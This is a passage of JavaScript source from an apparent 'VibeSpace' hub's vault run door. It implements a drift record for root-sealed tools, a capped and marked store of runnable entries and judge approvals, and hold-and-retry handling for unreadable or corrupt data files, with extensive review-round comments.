    if (old) { try { timers.clear(old); } catch { } }
    const h = timers.set(() => { endTimers.delete(pair); onEnd(); grantEnded(g, g && g.spent ? 'used' : 'time'); }, Math.max(0, Number(g.until) - now()));   // B-a14b: a once-grant a run SPENT and still runs on: its end is «used», never «ran out»   // ≤ 8 hours (a 30-day «always» is read by its `until` — no timer that long)
    try { h && h.unref && h.unref(); } catch { }
    endTimers.set(pair, h);
  }

  // ── THE TOOL DRIFT STORE (round 15, NOT marked — nothing secret): the first-seen {path,dev,ino,size,mtime,sha256} of each
  // SEALED tool. The SEAL (root ownership) is the content fence; this store is a RECORD, never a gate. A later run whose bytes
  // or inode differ RECORDS the drift (an audit line + one notice the first time) and RUNS — root changed it. data/vault-run-tools.json.
  const TOOLS_FILE = path.join(dataDir, 'vault-run-tools.json');
  let toolsCache = null;
  // THE TOOLS RECORD UNDER THE STORE-READ LAW (r5363 / r5367, lane lg-vault-env; the data-store census's WRITTEN OVER row): the release
  // read ANY failure of this file as «no tools recorded» for the hub's life, and the next sealed run's driftNote wrote a fresh file
  // over the unread one — every other tool's baseline lost. Now a failed read is HELD (src/store-read-hold.js): nothing is written
  // over it, it is read again off the loop on the law's ladder, torn bytes are copied aside once and lifted empty. While held the
  // drift record records NOTHING and every sealed run proceeds exactly as before (the record never gates); at the lift recording
  // resumes from the file's own baselines. A drift missed while held: a tool's change in that window gets no audit line and no
  // For-you notice until its next run after the lift (compared then with the file's baseline, never with an empty one)
  const TOOLS_VALID = (v) => !!v && typeof v === 'object' && !Array.isArray(v) && (v.tools == null || (typeof v.tools === 'object' && !Array.isArray(v.tools)));
  const toolsOf = (v) => ({ v: 1, tools: v && v.tools && typeof v.tools === 'object' ? v.tools : {} });
  const toolsHold = HOLD.create({
    file: TOOLS_FILE, valid: TOOLS_VALID, code: 'vault_run_tools_unread', aside: (m) => `${TOOLS_FILE}.corrupt-${m}`,
    words: (h) => `vault-run-tools.json in VibeSpace's data folder could not be read (${h.code}); VibeSpace reads it again every few minutes. Nothing is written over it, and every sealed run goes on as before: a tool that changes meanwhile is recorded at its first run after it reads`,
    log: (m) => log('data/' + m),
    onLift: (v) => { toolsCache = toolsOf(v); },
  });
  /** the record (null while HELD: nothing is recorded, nothing written) — read at its first use in a life, as before */
  const toolsLoad = () => {
    if (toolsCache) return toolsCache;
    if (toolsHold.held()) return null;
    let read;
    try { read = { text: readBounded(TOOLS_FILE, STORE_MAX).toString('utf8') }; } catch (e) { read = { error: e }; }
    const a = SR.storeAnswer(read, { valid: TOOLS_VALID });
    const st = toolsHold.start(a);
    if (st === 'data') toolsCache = toolsOf(a.value);
    else if (st === 'missing') toolsCache = toolsOf(null);
    return toolsCache;   // null: held (unreadable, or torn bytes while their copy is made)
  };
  const toolsSave = () => { if (!toolsHold.writable('a tool drift record')) return; try { writeJsonAtomic(TOOLS_FILE, toolsCache); } catch (e) { log(`data/vault-run-tools.json could not be written (${(e && e.code) || e})`); } };
  // a digest→version LABEL for the drift line ONLY (the lane fixture's seam, named as such — the door NEVER gates on it; an
  // unknown sha RUNS and is labelled by its short sha). The shipped gh row seeds it with the lane's bundled gh.
  const ghVersionOf = (sha) => { try { const r = VR.knownToolOf('gh'); return (r && r.toolSha256 && r.toolSha256 === sha) ? (r.grammarVersion || null) : null; } catch { return null; } };
  // lane vault-standing-request: THE COMMAND TOKEN of a candidate (VR.commandCandidateOf) — {program, arg, sha, psha}: the
  // program's real path (+ its sha256 when an agent could rewrite it — programWritable), the first argument as a script's REAL
  // path + the sha256 of its bytes (≤ 1 MiB, read through one O_NOFOLLOW fd, never a FIFO's wait), or as the literal word. A
  // candidate whose script cannot be read, or a program whose bytes cannot be hashed, has NO token (the card asks each run).
  const progDigest = async (p) => { let fd = null; try { fd = fs.openSync(p, 'r'); const st = fstatOf(fd); return st && st.isFile() ? await digestOf(fd, st) : null; } catch { return null; } finally { if (fd != null) { try { fs.closeSync(fd); } catch { } } } };
  async function commandTokenOf(cand, cwd, { programWritable = false } = {}) {
    if (!cand || typeof cand.program !== 'string' || cand.program[0] !== '/') return null;
    let arg = cand.arg == null ? null : String(cand.arg), sha = null;
    if (arg != null) {
      const abs = path.resolve(String(cwd || '/'), arg);
      let real = null; if (!DOOR.blocked(abs)) { try { real = fs.realpathSync(abs); } catch { real = null; } }   // storage_blocked's rule: a blocked path is never stat'ed
      if (real && !DOOR.blocked(real)) { try { sha = crypto.createHash('sha256').update(readBounded(real, SCRIPT_PIN_MAX)).digest('hex'); arg = real; } catch { sha = null; } }
      if (cand.file && !sha) return null;   // a shell / an interpreter runs a SCRIPT — one that cannot be read pins nothing
    }
    let psha = null;
    if (programWritable) { psha = await progDigest(cand.program); if (!psha) return null; }
    const ok = GM.commandListOf([{ program: cand.program, pre: Array.isArray(cand.pre) ? cand.pre : [], arg, sha, psha }]);   // r2: every word up to and including the script
    return ok ? ok[0] : null;
  }
  const digestOf = (fd, st) => { const key = st ? `${st.dev}:${st.ino}:${st.size}:${st.mtimeMs}:${st.ctimeMs}` : null; if (key && digestMemo.has(key)) return digestMemo.get(key); const p = Promise.resolve(toolDigest(fd)); if (key) { if (digestMemo.size > 64) digestMemo.clear(); digestMemo.set(key, p); } return p; };
  const driftNote = (toolPath, st, sha, head, toolName) => {
    if (!sha) return;   // couldn't hash — nothing to record; the run still proceeds (the SEAL is the fence)
    try {   // round 16 (MINOR): the store is an audit aid, NEVER a gate — a read/update failure (a bad record, an unwritable file) never fails a sealed gh run
      const store = toolsLoad(); if (!store) return;   // HELD: nothing recorded this run (the run proceeds — the record never gates)
      const raw = store.tools[toolPath];
      const prev = (raw && typeof raw === 'object' && typeof raw.sha256 === 'string') ? raw : null;   // round 16 (MINOR): a MALFORMED record (not an object, or a non-string sha256 — a uid-writable store a prior hub or an agent could corrupt) is DISCARDED and rewritten as a fresh baseline; r15 read prev.sha256.slice on a number and THREW, failing EVERY sealed gh run forever
      const rec = { path: toolPath, dev: st ? st.dev : null, ino: st ? st.ino : null, size: st ? st.size : null, mtime: st ? Math.round(st.mtimeMs) : null, sha256: sha, version: ghVersionOf(sha), at: now() };
      if (!prev) { store.tools[toolPath] = rec; toolsSave(); return; }   // first run (or a discarded bad record): establish the baseline, no notice
      if (prev.sha256 === sha && prev.ino === rec.ino && prev.dev === rec.dev) return;   // unchanged — no record, no hash next time (the memo)
      const from = prev.version || prev.sha256.slice(0, 12), to = rec.version || sha.slice(0, 12);
      const firstNotice = prev.noticedSha !== sha; rec.noticedSha = sha;
      store.tools[toolPath] = rec; toolsSave();
      audit('vault-run-tool-drift', { tool: toolName, path: toolPath, from, to, firstNotice });   // the drift RECORD — a root-owned tool the hub trusts changed (a package roll); it RUNS
      if (firstNotice) {
        log(`vault-run-door: ${toolName} changed since the last run: ${from} → ${to} (a root-owned tool — it runs; the seal is the content fence, the digest is a drift record)`);
        if (userTodos) try { userTodos.add(VAULT_INBOX_KEY, { origin: 'vault', kind: 'notice', urgency: 'normal', by: 'agent', sessionName: 'Vault', text: `${toolName} on this machine changed: ${from} → ${to} (a root-owned tool — runs continue)`, detail: `${toolName} (${toolPath}) is sealed by root ownership, so the vault trusts whatever root installs there. Its bytes changed since the last run (${from} → ${to}) — root (a package roll or a reinstall) replaced it, and runs continue. This is a notice; nothing to do.`, i18n: { text: { key: '{tool} on this machine changed: {from} → {to} (a root-owned tool — runs continue)', params: { tool: toolName, from, to } }, detail: [{ key: '{tool} ({path}) is sealed by root ownership, so the vault trusts whatever root installs there. Its bytes changed since the last run ({from} → {to}) — root (a package roll or a reinstall) replaced it, and runs continue. This is a notice; nothing to do.', params: { tool: toolName, path: toolPath, from, to } }] } }); } catch (e) { try { log(`vault-run-door: the ${toolName} drift notice could not be filed (${(e && e.message) || e})`); } catch { } }   // round 17 (item 3): ONE For-you FYI row (no decision) per (tool, hub) until the next drift — noticedSha dedupes; the store write above already recorded the drift, so a notice failure never disturbs the record
      }
    } catch (e) { try { log(`vault-run-door: the tool drift store could not be read/updated (${(e && e.code) || e}) — the run proceeds (the seal is the content fence)`); } catch { } }
  };

  // ── THE STORE (marked by the vault) ──
  // lane vault-use-grants round 3 (MAJOR item 2): every list the store serializes is CAPPED HERE (the canonical body), so what
  // is marked is always the capped form and the reader reproduces it byte-for-byte — a write that is unbounded while the reader
  // slices wiped the whole store (the mark stopped verifying) in round 2. Each list drops the OLDEST past its cap.
  const AP_MAX = 256, REVOKE_MAX = 512, ENTRY_MAX = Number.isInteger(entryMax) && entryMax > 0 ? entryMax : 256;
  // round 9 (MINOR): ONE bound for `runnable` AND `opened`. r7 sliced `opened` to ENTRY_MAX but wrote `runnable` UNCAPPED, so an
  // entry past the cap reloaded as ON with no `opened` record = OWNER-opened = every member usable (fail OPEN — the opposite of
  // the audit's «fail closed»). Now `runnable` is capped too and `opened` holds ONLY kept-runnable entries: an entry past the cap
  // drops from BOTH ⇒ reloads OFF (the owner re-opens) — a paused member is never silently un-paused by a restart. round 10
  // (MINOR): the cut drops the OLDEST past the cap, never the entry the owner JUST toggled on; `save` rebuilds the live sets
  // from the PERSISTED (capped) body, so the bound bites in MEMORY immediately — r9 kept the uncapped set as `db`, so a past-cap
  // entry ran ON until the next reload, then OFF. round 11 (MINOR): ONE eviction order on disk AND in memory (newest kept,
  // oldest dropped; ties by id) — r10 used `slice(-ENTRY_MAX)` over Set insertion order, which did NOT survive a reload (load
  // rebuilds the Set from the lexicographically-SORTED disk array, so the next cut dropped the smallest id, not the oldest), and
  // `suspended` was kept lexicographically-FIRST on disk but newest-in-memory — the «paused» words flipped across a restart.
  // round 12 (MAJOR M3, the r11 regression): the stamp is the entry's LAST TOGGLE time, in a dedicated `touched` map (id → ms)
  // that rides the mark and covers runnable AND suspended — NOT `opened[id].at` (r11 read that, but a MANUAL ON deletes the
  // `opened` record, so its stamp was 0 ⇒ sorted oldest ⇒ the entry the owner just switched on was evicted at the cap while
  // setRunnable answered open:true, and every suspended entry — `opened` is runnable-only — had stamp 0 so its trim kept the
  // largest ids, not the newest). `setRunnable` stamps `touched[id]` on EVERY toggle (press ON, manual ON, OFF) — B-be21: the later of now() and one past the newest stamp kept, an order that only moves forward — so the
  // entry an action just touched is the NEWEST and is never the one that action evicts; a no-toggle-yet entry (a pre-r12 store)
  // is stamp 0 and sorts by id. The serialized array stays sorted lexicographically so the mark verifies.
  const stampAt = (at, id) => (at && Number(at[id])) || 0;
  const keepNewest = (ids, at, max) => [...ids].sort((a, b) => (stampAt(at, a) - stampAt(at, b)) || (a < b ? -1 : a > b ? 1 : 0)).slice(-max);
  // B-574d: `pressing` = the presses whose rows are on their way to the disk, each with what it changed here (standOpen, pressesOfBefore) → { id, by, claim: what it gave (landedAs), entries: [{ id, gid: its member's grant id, had: that one was
  // resumed before it, stamp: the entry's toggle by then, flip: null | what a switch that it turned on was before }], evicted: what the cap turned off for it }. One spelling for the write and the read, so the mark verifies
  const PRESS_MAX = 32, PRESS_ID = /^pr-[0-9a-f]{12}$/, whole = (v) => (v == null ? null : Math.floor(Number(v)) || 0), idsOf = (l) => (Array.isArray(l) ? l : []).filter((x) => typeof x === 'string').slice(0, 64);
  const openMark = (o) => (o && typeof o === 'object' ? { at: whole(o.at) || 0, resumed: Object.fromEntries(Object.keys(o.resumed || {}).sort().slice(0, AP_MAX).map((g) => [g, whole(o.resumed[g]) || 0])) } : null);
  const pressOf = (x) => ({ id: x.id, by: String(x.by || 'user').slice(0, 40), claim: { principal: String(x.claim.principal), entries: idsOf(x.claim.entries), until: whole(x.claim.until), ...(x.claim.windowFor ? { windowFor: '1h' } : { ...(typeof x.claim.scopeCmd === 'string' ? { scopeCmd: x.claim.scopeCmd } : {}), ...(Array.isArray(x.claim.scopeHosts) ? { scopeHosts: idsOf(x.claim.scopeHosts) } : {}) }) },
    entries: x.entries.map((e) => ({ id: e.id, gid: String(e.gid), had: e.had === true, stamp: whole(e.stamp), flip: e.flip ? { off: e.flip.off === true, opened: openMark(e.flip.opened), touched: whole(e.flip.touched) } : null })), evicted: (x.evicted || []).map((e) => ({ id: e.id, touched: whole(e.touched), opened: openMark(e.opened) })) });
  const okPress = (x) => !!x && typeof x === 'object' && PRESS_ID.test(String(x.id || '')) && !!x.claim && typeof x.claim === 'object' && [x.entries, x.evicted || []].every((l) => Array.isArray(l) && l.length <= ENTRY_MAX && l.every((e) => e && typeof e.id === 'string' && VI.parseRef(e.id)));
  const bodyOf = (d) => { const runSorted = keepNewest(d.runnable, d.touched, ENTRY_MAX).sort(); const runSet = new Set(runSorted); const suspSorted = d.suspended && d.suspended.size ? keepNewest(d.suspended, d.touched, ENTRY_MAX).sort() : []; const keepId = new Set([...runSorted, ...suspSorted]); return JSON.stringify({ v: 1, gen: Number(d.gen) || 0, runnable: runSorted, ...(suspSorted.length ? { suspended: suspSorted } : {}), always: d.always.slice().sort((a, b) => (a.conv + a.key).localeCompare(b.conv + b.key)),
    ...(d.policies && Object.keys(d.policies).length ? { policies: Object.fromEntries(Object.keys(d.policies).sort().slice(0, ENTRY_MAX).map((k) => [k, d.policies[k]])) } : {}),   // lane vault-use-grants (R4): only when there is one — a body without them is marked as before
    ...(d.policyRevoked && d.policyRevoked.length ? { policyRevoked: d.policyRevoked.slice().sort((a, b) => (a.conv + a.key).localeCompare(b.conv + b.key)).slice(0, REVOKE_MAX) } : {}),
    ...(d.policyApproved && Object.keys(d.policyApproved).length ? { policyApproved: Object.fromEntries(Object.keys(d.policyApproved).sort().slice(0, ENTRY_MAX).map((k) => [k, { n: Number(d.policyApproved[k].n) || 0, lastAt: Number(d.policyApproved[k].lastAt) || 0, shapes: (d.policyApproved[k].shapes || []).slice(-AP_MAX).map((s) => ({ conv: s.conv, key: s.key, ...(s.shape ? { shape: s.shape } : {}), ...(Number.isSafeInteger(s.at) ? { at: s.at } : {}) })), items: (d.policyApproved[k].items || []).slice(-AP_MAX) }])) } : {}),   // lane vault-use-grants round 2 (MAJOR): the judge's approvals ride the marked store so a Revoke survives a restart — ONE canonical key order AND cap so save and load serialize identically (the mark verifies); `shape` = the coarse shape key the Revoke covers (round 3)
    ...(d.policyHours && Object.keys(d.policyHours).length ? { policyHours: Object.fromEntries(Object.keys(d.policyHours).sort().slice(0, HOUR_MAX).map((k) => [k, (d.policyHours[k] || []).map((t) => Math.floor(Number(t)) || 0).slice(-POLICY_PER_HOUR)])) } : {}),   // round 4 (item 5): the per-hour judge COUNTER rides the marked store too — a restart inside the hour does not reset it (an in-memory counter is a free bypass by restart); same canonical order + cap so the mark verifies
    ...(d.opened && Object.keys(d.opened).length ? { opened: Object.fromEntries(Object.keys(d.opened).filter((k) => runSet.has(k)).sort().slice(0, ENTRY_MAX).map((k) => [k, { at: Math.floor(Number(d.opened[k] && d.opened[k].at)) || 0, resumed: Object.fromEntries(Object.keys((d.opened[k] && d.opened[k].resumed) || {}).sort().slice(0, AP_MAX).map((g) => [g, Math.floor(Number(d.opened[k].resumed[g])) || 0])) }])) } : {}),
    ...(d.touched && Object.keys(d.touched).length ? { touched: Object.fromEntries(Object.keys(d.touched).filter((k) => keepId.has(k)).sort().map((k) => [k, Math.floor(Number(d.touched[k])) || 0])) } : {}), ...(d.pressing && d.pressing.length ? { pressing: d.pressing.slice(-PRESS_MAX).map(pressOf) } : {}) }); };   // round 12 (MAJOR M3): `touched` = each entry's last-toggle clock (id → ms), filtered to the kept runnable ∪ suspended, sorted + floored so the mark verifies — the ONE stamp keepNewest evicts by (never `opened[id].at`, which a manual ON drops ⇒ r11 evicted the just-toggled entry). round 7 (MAJOR item 2): HOW each ON entry is open — `opened[id]` exists ONLY when a PRESS («Always» for one conversation) flipped the switch; it holds the RESUMED grant-ids (the card's own + each ↻ + a member the owner adds while open). Its absence while ON = the owner opened it (every member usable). What is STORED is the RESUMED set, so a cap drop PAUSES (fail closed) — never un-pauses. round 9: ONLY a kept-runnable entry rides (an entry dropped from the capped `runnable` drops its press marker too — it reloads OFF, never ON-without-a-marker). Rides the mark; same canonical order + cap so it verifies.
  const okPolicy = (x) => x && typeof x === 'object' && typeof x.text === 'string' && x.text.length > 0 && x.text.length <= DM.VAULT_POLICY_MAX;
  const policiesOf = (raw) => { const out = {}; if (raw && typeof raw === 'object' && !Array.isArray(raw)) for (const [k, x] of Object.entries(raw).slice(0, ENTRY_MAX)) if (VI.parseRef(k) && okPolicy(x)) out[k] = { text: x.text, at: Number(x.at) || null, by: String(x.by || 'user').slice(0, 40) }; return out; };
  const revokedOf = (raw) => (Array.isArray(raw) ? raw : []).filter((x) => x && typeof x.conv === 'string' && typeof x.key === 'string').slice(0, REVOKE_MAX).map((x) => ({ conv: x.conv, key: x.key, ...(Number.isSafeInteger(x.from) ? { from: x.from } : {}), ...(Number.isSafeInteger(x.at) ? { at: x.at } : {}) }));   // (row B-0b2c: from when the judge approved for it, and when the owner took that back; one of before has neither)
  const approvedOf = (raw) => { const out = {}; if (raw && typeof raw === 'object' && !Array.isArray(raw)) for (const [k, x] of Object.entries(raw).slice(0, ENTRY_MAX)) if (VI.parseRef(k) && x && typeof x === 'object') out[k] = { n: Number(x.n) || 0, lastAt: Number(x.lastAt) || 0, shapes: (Array.isArray(x.shapes) ? x.shapes : []).filter((s) => s && typeof s.conv === 'string' && typeof s.key === 'string').slice(-AP_MAX).map((s) => ({ conv: s.conv, key: s.key, ...(typeof s.shape === 'string' ? { shape: s.shape } : {}), ...(Number.isSafeInteger(s.at) ? { at: s.at } : {}) })), items: (Array.isArray(x.items) ? x.items : []).filter((i) => typeof i === 'string').slice(-AP_MAX) }; return out; };   // the SAME field order AND caps as bodyOf emits so the mark verifies on read
  const okAlways = (a) => a && typeof a.conv === 'string' && typeof a.key === 'string' && a.key.startsWith(VR.SHAPE_V + ':') && (a.until === null || Number.isFinite(a.until)) && Array.isArray(a.entries);
  let lastGen = 0;   // the newest generation this hub read or wrote — an older copy is a replay (the review: a saved copy restored)
  // 主开发 r2920 — THE STORE HELD: { why, code, tries } while data/vault-run.json gives no answer; null when it reads
  const STORE_VALID = (d) => !!d && typeof d === 'object' && !Array.isArray(d);
  let storeHeld = null, heldTimer = null;
  let heldBefore = false, missingSeen = 0;   // a read failed since the last DATA read · how many «missing» answers came after it
  let carryOwed = false;   // a load's migration carries not yet run (owed by the owner's Save's door, run at the next load)
  let notesOwed = false;   // B-574d: a press's note of before this start that a row could not answer for (pressesOfBefore)
  let tornAside = null;   // the torn bytes' copy in flight — every owner write waits for it (refused by name): until it lands, the file is their only copy
  const TORN_UNKEPT = 'its bytes did not parse and could not be kept aside, so the file is their only copy';   // the law (src/store-read.js afterSetAside): never written over
  const COPY_LOOK = 20, PART_AGE_MS = 24 * 3600e3;   // 主开发 r3040 (a), the family's way (src/store-read-hold.js): the newest copies of torn bytes compared at a keep
  // 主开发 r3040 (c): A HOLD THAT CANNOT MEND BY ITSELF says its cause and what to do (never «try again in a minute» for ever); the read
  // again goes on, so the person's fix lifts it
  const HELD_CAUSE = Object.freeze({
    ELOOP: { cause: 'link', said: 'is a link, and VibeSpace never follows one', fix: 'put the real file in its place (or remove the link)' },
    EFBIG: { cause: 'too_large', said: `is larger than its bound (${STORE_MAX / (1024 * 1024)} MiB)`, fix: 'move it aside' },
    ENOTREG: { cause: 'not_a_file', said: 'is not a regular file (a folder, a pipe or a device)', fix: 'move it aside' },
  });
  /** 主开发 r3040 (the must + (b)): THE HOLD IS ASKED FIRST — every owner write while the store is held (or while its torn bytes' copy
   *  is in flight) is refused BY NAME before anything is touched → the refusal, or null */
  function heldNow() {
    if (storeHeld) {
      const c = HELD_CAUSE[storeHeld.code];
      return named('store_held', c ? { why: storeHeld.why, cause: c.cause, words: `the vault's run store (${STORE_FILE}) ${c.said}, so it is HELD: nothing was changed and nothing is written over it — ${c.fix}; it is read again by itself` } : { why: storeHeld.why });
    }
    if (tornAside) return named('store_held', { why: 'its bytes did not parse and are being kept aside first' });
    return null;
  }
  /** 主开发 r3147 (1) — THE ONE DOOR: every owner door and every press road starts HERE. The store is LOADED first (a load can SET the
   *  hold: a read that fails, torn bytes whose copy starts), THEN the hold is asked — never the other order. → { d } (the store; null
   *  while locked) or { held } (the refusal by name). No door calls load() or heldNow() before it (test-vault-run ⑥c 10 reads the source) */
  function ownerLoad({ carry = true } = {}) { const d = load({ carry }); const h = heldNow(); return h ? { held: h } : { d }; }
  /** 主开发 r3147 (2), narrowed by r3267 (2): an answer that IS the hold (its code: this store's or the grants' marks') → itself: the card
   *  or the request stays OPEN; else null. ONE helper for the three press callers and the legacy save */
  /** 主开发 r3255: THE GRANTS' OWN MARKS held (vault-use-marks.json under the store-read law) — asked through the name the PRODUCTION
   *  object carries: src/server/vault-use-grants.js `marksUnread()` (its words, or null), the module the wiring hands this door
   *  (src/server/mounts-plugins-wiring.js: `useGrants: vaultUseGrants`). → the marks' refusal by name, or null */
  function marksHeldOf() {
    if (!useGrants || typeof useGrants.marksUnread !== 'function') return null;
    let w = null; try { w = useGrants.marksUnread(); } catch { w = null; }
    return w ? { ok: false, code: MARKS_HELD, words: String(w), why: 'the vault-use marks are held' } : null;
  }
  const MARKS_HELD = 'vault_use_marks_unread', HOLD_CODES = new Set(['store_held', MARKS_HELD]);   // the holds a press waits out (this store's, the grants' marks)
  function heldIn(r) { return r && !r.ok && HOLD_CODES.has(r.code) ? r : null; }   // 主开发 r3267 (2): the held code only — a «restore failed» (rows maybe not put back, its audit filed) is never taken for «nothing changed»
  /** ONE law for every read of the store (the load's and the read again's) → 'held', or the answer to apply. Only the LOAD's own read
   *  (`applied`) of data clears the hold's memory: a read again that answered lifts the hold, and the load that follows is judged too */
  function lawOf(a, { applied = true } = {}) {
    if (a.state === 'unreadable') { missingSeen = 0; hold(a.code); return 'held'; }
    if (a.state === 'missing' && heldBefore) {
      if (++missingSeen < 2) { hold('missing right after unreadable', storeRetry.missingMs); return 'held'; }   // read once more before it counts as a new store
      heldBefore = false; missingSeen = 0; return a;
    }
    if (a.state === 'data' || a.state === 'corrupt') { missingSeen = 0; if (applied) heldBefore = false; }   // bytes were there: a later «missing» is read once more again
    return a;
  }
  function hold(code, soonMs = null, said = null) {
    const first = !storeHeld, c = HELD_CAUSE[code];
    if (said == null) said = c ? `it ${c.said} — ${c.fix}` : `the read failed (${code})`;
    heldBefore = true;
    storeHeld = { why: `held — ${said}; it is read again by itself`, code, tries: storeHeld ? storeHeld.tries : 0 };
    if (first) { log(`data/${STORE_FILE}: ${said} — HELD: the door stays closed for runs, every switch is refused by name, nothing is written over it; read again off the loop`); audit('vault-run-store-held', { why: `data/${STORE_FILE}: ${said} — held, read again by itself` }); }
    readAgainLater(soonMs);
  }
  function readAgainLater(ms = null) {
    if (heldTimer) return;
    const wait = ms == null ? SR.retryDelay(storeHeld.tries + 1, storeRetry) : ms;
    heldTimer = timers.set(() => { heldTimer = null; readAgain().catch((e) => { log(`data/${STORE_FILE}: a read again failed (${(e && e.message) || e})`); if (storeHeld) readAgainLater(); }); }, wait);   // one read in flight
    heldTimer?.unref?.();
  }
  async function readAgain() {   // OFF THE LOOP: the read's own fd, its own size bound, read WHOLE (a short read reads on — 主开发 r3040's lens)
    if (!storeHeld) return;
    storeHeld.tries++;
    let read;
    try { const fh = await fs.promises.open(FILE, fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW || 0) | (fs.constants.O_NONBLOCK || 0)); try { const st = await fh.stat(); if (!st.isFile()) throw Object.assign(new Error('not a regular file'), { code: 'ENOTREG' }); if (st.size > STORE_MAX) throw Object.assign(new Error('too large'), { code: 'EFBIG' });   // the load's own read, off the loop (no link followed, a regular file, bounded)
      const b = Buffer.alloc(st.size); const n = await readWhole(fh, b, 0, st.size, 0, 'the vault run store');   /* r7700 / r7717: the whole file or «not read» — the read again's own catch asks again later, never torn bytes judged */ const buf = b.subarray(0, n); read = { text: buf.toString('utf8'), buf }; } finally { await fh.close(); } } catch (e) { read = { error: e }; }
    if (!storeHeld) return;
    const tries = storeHeld.tries;
    const a = SR.storeAnswer(read, { valid: STORE_VALID });
    if (lawOf(a, { applied: false }) === 'held') return;   // held again: the same record (its tries), the next read scheduled
    if (a.state === 'corrupt' && !(await keepTornAside(read.buf))) { if (storeHeld) hold('not set aside', null, TORN_UNKEPT); return; }   // torn bytes with no copy yet: held, read again later
    storeHeld = null; db = null; dbEpoch = -1;   // LIFTED: the next load reads the file as at a start (through the same law) — no restart, every switch the owner made stands
    log(`data/${STORE_FILE} reads again (after ${tries} read(s)) — the hold is lifted`);
    audit('vault-run-store-read-again', { tries });
  }
  /** 主开发 r3040 (a) — THE TORN BYTES' COPY, the family's way (src/store-read-hold.js keep): a copy of THESE bytes already beside the
   *  store (the same size, the same bytes — the newest COPY_LOOK copies compared) IS their copy; else they are written WHOLE under a
   *  temporary name, synced, and put in place under a dated name (0600) only when whole — a partial is removed, never taken for a copy. No
   *  digest of the store's bytes in a name. → a promise of true (kept) or false (not kept: the file is their only copy — held) */
  async function keepTornAside(buf) {
    const bytes = Buffer.isBuffer(buf) ? buf : Buffer.from(String(buf == null ? '' : buf), 'utf8');
    const prefix = `${STORE_FILE}.corrupt-`;
    let all = [];
    try { all = (await fs.promises.readdir(dataDir)).filter((n) => n.startsWith(prefix)); } catch { all = []; }
    for (const n of all.filter((x) => x.includes('.part-'))) {   // 主开发 r3147 (5): a .part- left by a crash mid-copy is never a copy — reaped by the keep once it is a day old
      try { const p = path.join(dataDir, n); const st = await fs.promises.lstat(p); if (st.isFile() && now() - st.mtimeMs > PART_AGE_MS) await fs.promises.unlink(p); } catch { /* gone, or not ours to judge */ }
    }
    const names = all.filter((n) => !n.includes('.part-')).sort().slice(-COPY_LOOK);
    for (const n of names.reverse()) {
      try { const p = path.join(dataDir, n); const st = await fs.promises.lstat(p); if (st.isFile() && st.size === bytes.length && (await fs.promises.readFile(p)).equals(bytes)) return true; } catch { /* not this one */ }
    }
    const stamp = new Date(now()).toISOString().replace(/[:.]/g, '-');
    for (let k = 0; k < 5; k++) {
      const to = path.join(dataDir, `${prefix}${stamp}${k ? '-' + k : ''}`);
      try { await fs.promises.lstat(to); continue; } catch (e) { if (!e || e.code !== 'ENOENT') break; }   // that name is taken: the next one
      const part = `${to}.part-${process.pid}-${crypto.randomBytes(4).toString('hex')}`;
      try { const fh = await fs.promises.open(part, 'wx', 0o600); try { await fh.writeFile(bytes); await fh.sync(); } finally { await fh.close(); } await fs.promises.rename(part, to); } catch (e) {   // written, SYNCED, then named: the copy is the bytes' keepsake — a sync that fails fails the keep (held)
        try { await fs.promises.unlink(part); } catch { /* never made */ }
        log(`data/${STORE_FILE}'s torn bytes could not be kept aside (${(e && e.code) || e}) — HELD: never written over`);
        return false;
      }
      log(`data/${STORE_FILE} did not parse — its bytes kept aside whole as data/${path.basename(to)}; the door fails closed`);
      return true;
    }
    log(`data/${STORE_FILE}'s torn bytes found no free name to be kept aside under — HELD: never written over`);
    return false;
  }
  let refusedNoted = null;   // the last `why` filed in For-you — so a refused store is reported once, not every read
  // round 3 (MAJOR item 6) + round 4 (MAJOR item 5): THIS use's OWN per-hour judge bound (the door's counter, per conversation),
  // the SECOND fence beside the engine's atomic `perHour: 30` (per caller, restored in the wiring). The counter is BOOKED
  // synchronously BEFORE the await (reserve; a refused judgment releases its slot) so concurrent runs can never each pass a
  // check-then-write race, and it rides the MARKED store so a restart inside the hour does not reset it (persisted; the
  // threat `an in-memory counter is a free bypass by restart`). The window is `conv \n entryIds` → recent judge-call ms.
  const POLICY_PER_HOUR = 30, HOUR_MAX = 64;
  const hoursOf = (raw) => { const out = {}; if (raw && typeof raw === 'object' && !Array.isArray(raw)) for (const [k, v] of Object.entries(raw).slice(0, HOUR_MAX)) if (typeof k === 'string' && Array.isArray(v)) out[k] = v.map((t) => Math.floor(Number(t)) || 0).filter((t) => t > 0).slice(-POLICY_PER_HOUR); return out; };
  // round 6 (MAJOR item 4): the per-member PAUSE marks — { resourceId: { grantId: whenMs } } (a grant the owner's OFF paused).
  const openedOf = (raw) => { const out = {}; if (raw && typeof raw === 'object' && !Array.isArray(raw)) for (const [k, v] of Object.entries(raw).slice(0, ENTRY_MAX)) if (VI.parseRef(k) && v && typeof v === 'object' && !Array.isArray(v)) { const resumed = {}; const rr = v.resumed && typeof v.resumed === 'object' && !Array.isArray(v.resumed) ? v.resumed : {}; for (const [g, t] of Object.entries(rr).slice(0, AP_MAX)) if (VUG.ID_RE ? VUG.ID_RE.test(g) : typeof g === 'string') resumed[g] = Math.floor(Number(t)) || 0; out[k] = { at: Math.floor(Number(v.at)) || 0, resumed }; } return out; };
  const touchedOf = (raw) => { const out = {}; if (raw && typeof raw === 'object' && !Array.isArray(raw)) for (const [k, t] of Object.entries(raw).slice(0, 2 * ENTRY_MAX)) if (VI.parseRef(k)) out[k] = Math.floor(Number(t)) || 0; return out; };   // round 12 (M3): the last-toggle clock parsed back; `2 * ENTRY_MAX` — it covers runnable AND suspended (each capped ENTRY_MAX). bodyOf re-filters to the kept set, so the mark verifies whatever extra a hand-edited file carried
  // round 7 (MAJOR item 2): THE ONE fact the judge, the list (runnableFor) and the window (rowFacts) read — is a member usable
  // right now? The entry must be ON (`runnable`, the allow-list). `opened[id]` means a PRESS opened it ⇒ only a RESUMED grant-id
  // is usable; its absence while ON means the OWNER opened it (manual ON ⇒ every member usable). A paused member is NEVER
  // un-paused by another conversation's press. The window and the judge can never drift because they call THIS.
  const memberUsable = (d, id, gid) => !!(d && d.runnable.has(id) && (!d.opened || !d.opened[id] || (d.opened[id].resumed && d.opened[id].resumed[gid])));
  const pressOpened = (d, id) => !!(d && d.opened && d.opened[id]);
  /** Add ONE grant-id to an entry's RESUMED set (the shared core of resumeGrant and «Always»'s per-member un-pause). A no-op
   *  unless the entry is press-opened (a manual-ON entry needs no mark; an OFF entry is held by the switch). */
